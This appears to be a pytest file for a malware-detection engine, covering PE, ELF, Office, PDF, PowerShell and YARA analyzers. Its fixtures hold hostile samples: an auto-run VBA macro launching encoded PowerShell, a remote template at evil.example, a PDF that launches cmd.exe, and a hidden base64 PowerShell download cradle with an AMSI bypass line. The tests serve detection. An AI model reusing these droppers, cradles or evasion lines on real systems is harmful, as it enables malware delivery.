"""Tests for expanded PE IAT/section analysis, ELF, Office/PDF documents, scripts, and YARA externals."""

from __future__ import annotations

import base64
import hashlib
import struct
import zipfile
import zlib
from pathlib import Path

from sentinel.engine.detection.base import FileContext
from sentinel.engine.detection.document_analyzer import DocumentStaticAnalyzer
from sentinel.engine.detection.elf_analyzer import ELFStaticAnalyzer, parse_elf_bytes
from sentinel.engine.detection.script_analyzer import ScriptStaticAnalyzer
from sentinel.engine.detection.static_analyzer import PEStaticAnalyzer, parse_pe_bytes
from sentinel.engine.detection.yara_engine import YaraDetector
from sentinel.engine.intelligence.definitions import YaraRuleDefinition
from sentinel.engine.models import EvidenceStrength


def _build_pe_with_iat_and_rwx() -> bytes:
    """Build a valid 64-bit PE with RWX .upx0 section and genuine Import Directory + ILT symbols."""
    buf = bytearray(4096)
    buf[0:2] = b"MZ"
    struct.pack_into("<I", buf, 0x3C, 0x80)
    pe = 0x80
    buf[pe : pe + 4] = b"PE\x00\x00"
    struct.pack_into("<HHIIIHH", buf, pe + 4, 0x8664, 2, 1700000000, 0, 0, 240, 0x0022)
    opt = pe + 24
    struct.pack_into("<H", buf, opt, 0x020B)
    struct.pack_into("<I", buf, opt + 16, 0x1000)
    struct.pack_into("<Q", buf, opt + 24, 0x140000000)
    struct.pack_into("<II", buf, opt + 32, 0x1000, 0x200)
    struct.pack_into("<I", buf, opt + 60, 0x400)
    struct.pack_into("<I", buf, opt + 108, 16)
    # Import Directory at DataDirectory[1] -> opt + 112 + 8 = opt + 120; RVA=0x2000, Size=40
    struct.pack_into("<II", buf, opt + 120, 0x2000, 40)

    sec0 = opt + 240
    buf[sec0 : sec0 + 8] = b".upx0\x00\x00\x00"
    struct.pack_into("<IIII", buf, sec0 + 8, 0x400, 0x1000, 0x400, 0x400)
    struct.pack_into("<I", buf, sec0 + 36, 0xE0000020)  # R|W|X

    sec1 = sec0 + 40
    buf[sec1 : sec1 + 8] = b".idata\x00\x00"
    struct.pack_into("<IIII", buf, sec1 + 8, 0x400, 0x2000, 0x400, 0x800)
    struct.pack_into("<I", buf, sec1 + 36, 0xC0000040)

    # .idata raw starts at 0x800 (RVA 0x2000): IMAGE_IMPORT_DESCRIPTOR at 0x800
    # ILT at RVA 0x2040 (raw 0x840), DLL Name at RVA 0x2080 (raw 0x880)
    struct.pack_into("<IIIII", buf, 0x800, 0x2040, 0, 0, 0x2080, 0x2040)
    buf[0x880 : 0x880 + 13] = b"KERNEL32.dll\x00"
    # 3 ILT 64-bit hint/name entries at raw 0x840, pointing to RVAs 0x2100, 0x2120, 0x2140
    struct.pack_into("<QQQQ", buf, 0x840, 0x2100, 0x2120, 0x2140, 0)
    for rva_off, api in ((0x900, b"VirtualAllocEx"), (0x920, b"WriteProcessMemory"), (0x940, b"CreateRemoteThread")):
        struct.pack_into("<H", buf, rva_off, 0)
        buf[rva_off + 2 : rva_off + 2 + len(api) + 1] = api + b"\x00"

    return bytes(buf)


def test_pe_iat_rwx_and_packer_detection(tmp_path: Path):
    pe_bytes = _build_pe_with_iat_and_rwx()
    info = parse_pe_bytes(pe_bytes)
    assert info.valid is True
    assert ".upx0" in info.rwx_sections
    assert ".upx0" in info.suspicious_section_names
    assert "KERNEL32.dll" in info.imported_dlls
    assert {"VirtualAllocEx", "WriteProcessMemory", "CreateRemoteThread"}.issubset(
        set(info.imported_apis)
    )

    sample = tmp_path / "loader.exe"
    sample.write_bytes(pe_bytes)
    ctx = FileContext(
        path=sample,
        file_type="pe_executable",
        size_bytes=len(pe_bytes),
        sha256=hashlib.sha256(pe_bytes).hexdigest(),
        header=pe_bytes[:256],
        content=pe_bytes,
        content_complete=True,
    )
    ev = PEStaticAnalyzer().inspect(ctx)
    ids = {e.identifier for e in ev}
    assert {"pe_rwx_section", "pe_packer_layout", "pe_injection_api_cluster"}.issubset(ids)
    cluster = next(e for e in ev if e.identifier == "pe_injection_api_cluster")
    assert cluster.strength == EvidenceStrength.MODERATE


def test_elf_parser_and_evasive_detection(tmp_path: Path):
    buf = bytearray(512)
    buf[0:16] = b"\x7fELF\x02\x01\x01" + b"\x00" * 9
    # 2 program headers at offset 64
    struct.pack_into("<HHIQQQIHHHHHH", buf, 16, 2, 62, 1, 0x1000, 64, 0, 0, 64, 56, 2, 64, 0, 0)
    # PHDR 0: PT_LOAD with PF_R|PF_W|PF_X (7)
    struct.pack_into("<IIQQQQQQ", buf, 64, 1, 7, 0, 0x400000, 0x400000, 512, 512, 0x1000)
    # PHDR 1: PT_GNU_STACK with PF_R|PF_W|PF_X (7)
    struct.pack_into("<IIQQQQQQ", buf, 120, 0x6474E551, 7, 0, 0, 0, 0, 0, 16)
    buf[256:292] = b"memfd_create\x00LD_PRELOAD\x00UPX!"

    info = parse_elf_bytes(bytes(buf))
    assert info.valid is True
    assert info.has_rwx_segment is True
    assert info.has_rwx_stack is True

    sample = tmp_path / "implant"
    sample.write_bytes(bytes(buf))
    ctx = FileContext(
        path=sample,
        file_type="elf_binary",
        size_bytes=len(buf),
        sha256=hashlib.sha256(buf).hexdigest(),
        header=bytes(buf[:256]),
        content=bytes(buf),
        content_complete=True,
    )
    ev = ELFStaticAnalyzer().inspect(ctx)
    ids = {e.identifier for e in ev}
    assert {"elf_rwx_segment", "elf_executable_stack", "elf_evasive_loader_cluster"}.issubset(ids)


def test_document_analyzer_macros_external_rels_and_obfuscated_pdf(tmp_path: Path):
    analyzer = DocumentStaticAnalyzer()

    # 1. OOXML macro dropper
    docm = tmp_path / "invoice.docm"
    with zipfile.ZipFile(docm, "w") as zf:
        zf.writestr("[Content_Types].xml", "<Types/>")
        zf.writestr(
            "word/vbaProject.bin",
            b"\x00Sub AutoOpen()\nCreateObject(\"WScript.Shell\").Run \"powershell -enc AAAA\"\nEnd Sub",
        )
    docm_bytes = docm.read_bytes()
    docm_ev = analyzer.inspect(
        FileContext(
            path=docm,
            file_type="zip_archive",
            size_bytes=len(docm_bytes),
            sha256=hashlib.sha256(docm_bytes).hexdigest(),
            header=docm_bytes[:256],
            content=docm_bytes,
            content_complete=True,
        )
    )
    assert any(e.identifier == "ooxml_vba_autoexec_dropper" for e in docm_ev)

    # 2. OOXML external template injection
    docx_ext = tmp_path / "template.docx"
    with zipfile.ZipFile(docx_ext, "w") as zf:
        zf.writestr("[Content_Types].xml", "<Types/>")
        zf.writestr(
            "word/_rels/settings.xml.rels",
            '<Relationships><Relationship Id="rId1" TargetMode="External" Target="https://evil.example/tpl.dotm"/></Relationships>',
        )
    ext_bytes = docx_ext.read_bytes()
    ext_ev = analyzer.inspect(
        FileContext(
            path=docx_ext,
            file_type="zip_archive",
            size_bytes=len(ext_bytes),
            sha256=hashlib.sha256(ext_bytes).hexdigest(),
            header=ext_bytes[:256],
            content=ext_bytes,
            content_complete=True,
        )
    )
    assert any(e.identifier == "ooxml_external_template_injection" for e in ext_ev)

    # 3. PDF with FlateDecode + hex-obfuscated /J#53 + /OpenAction + /Launch
    compressed_obj = zlib.compress(b"<< /O#70enAction << /S /L#61unch /F (cmd.exe) >> /J#53 (app.alert(1)) >>")
    pdf_bytes = (
        b"%PDF-1.7\n1 0 obj << /Filter /FlateDecode >>\nstream\n"
        + compressed_obj
        + b"\nendstream\nendobj\n%%EOF\n"
    )
    pdf_path = tmp_path / "exploit.pdf"
    pdf_path.write_bytes(pdf_bytes)
    pdf_ev = analyzer.inspect(
        FileContext(
            path=pdf_path,
            file_type="pdf_document",
            size_bytes=len(pdf_bytes),
            sha256=hashlib.sha256(pdf_bytes).hexdigest(),
            header=pdf_bytes[:256],
            content=pdf_bytes,
            content_complete=True,
        )
    )
    assert any(
        e.identifier == "pdf_launch_auto_exploit" and e.strength == EvidenceStrength.STRONG
        for e in pdf_ev
    )


def test_script_analyzer_base64_decode_and_backtick_obfuscation(tmp_path: Path):
    payload_cmd = "(New-Object System.Net.WebClient).DownloadString('https://example.invalid/p') | IEX"
    b64 = base64.b64encode(payload_cmd.encode("utf-16-le")).decode("ascii")
    ps_script = tmp_path / "stage.ps1"
    ps_text = f"powershell.exe -NoP -W Hidden -EncodedCommand {b64}\n$a = [Ref].Assembly.GetType('AmsiUtils')\n"
    ps_script.write_text(ps_text, encoding="utf-8")
    raw = ps_script.read_bytes()

    ev = ScriptStaticAnalyzer().inspect(
        FileContext(
            path=ps_script,
            file_type="script",
            size_bytes=len(raw),
            sha256=hashlib.sha256(raw).hexdigest(),
            header=raw[:256],
            content=raw,
            content_complete=True,
        )
    )
    assert len(ev) == 1
    assert ev[0].strength == EvidenceStrength.STRONG
    assert "download_cradle" in ev[0].metadata["indicators"]
    assert "amsi_etw_evasion" in ev[0].metadata["indicators"]


def test_yara_detector_externals_and_family_metadata():
    det = YaraDetector()
    rule = YaraRuleDefinition(
        rule_name="Test_PS_External_Rule",
        rule_content="""rule Test_PS_External_Rule {
    meta:
        source = "Unit Test"
        family = "Dropper.PS.External"
        rationale = "Verifies YARA external extension variable and family tag propagation"
        severity = "malicious"
    strings:
        $a = "CONTROLLED_STAGE_TWO_MARKER"
    condition:
        extension == ".ps1" and filesize > 10 and $a
}""",
        severity="malicious",
        source="Unit Test",
        rationale="Verifies YARA external extension variable and family tag propagation",
        version="1.0.0",
        review_status="verified",
        family="Dropper.PS.External",
    )
    det.load_rules_dict({"Test_PS_External_Rule": rule})
    assert det.compile_errors == []

    payload = b"# benign header\nCONTROLLED_STAGE_TWO_MARKER\n"
    # Non-.ps1 extension does not match condition
    assert det.scan_buffer(payload, extension=".txt") == []
    # .ps1 extension matches and carries family + matched_strings
    ev = det.scan_buffer(payload, extension=".ps1", filename="drop.ps1")
    assert len(ev) == 1
    assert ev[0].metadata["family"] == "Dropper.PS.External"
    assert any(str(s).startswith("$a") for s in ev[0].metadata["matched_strings"])
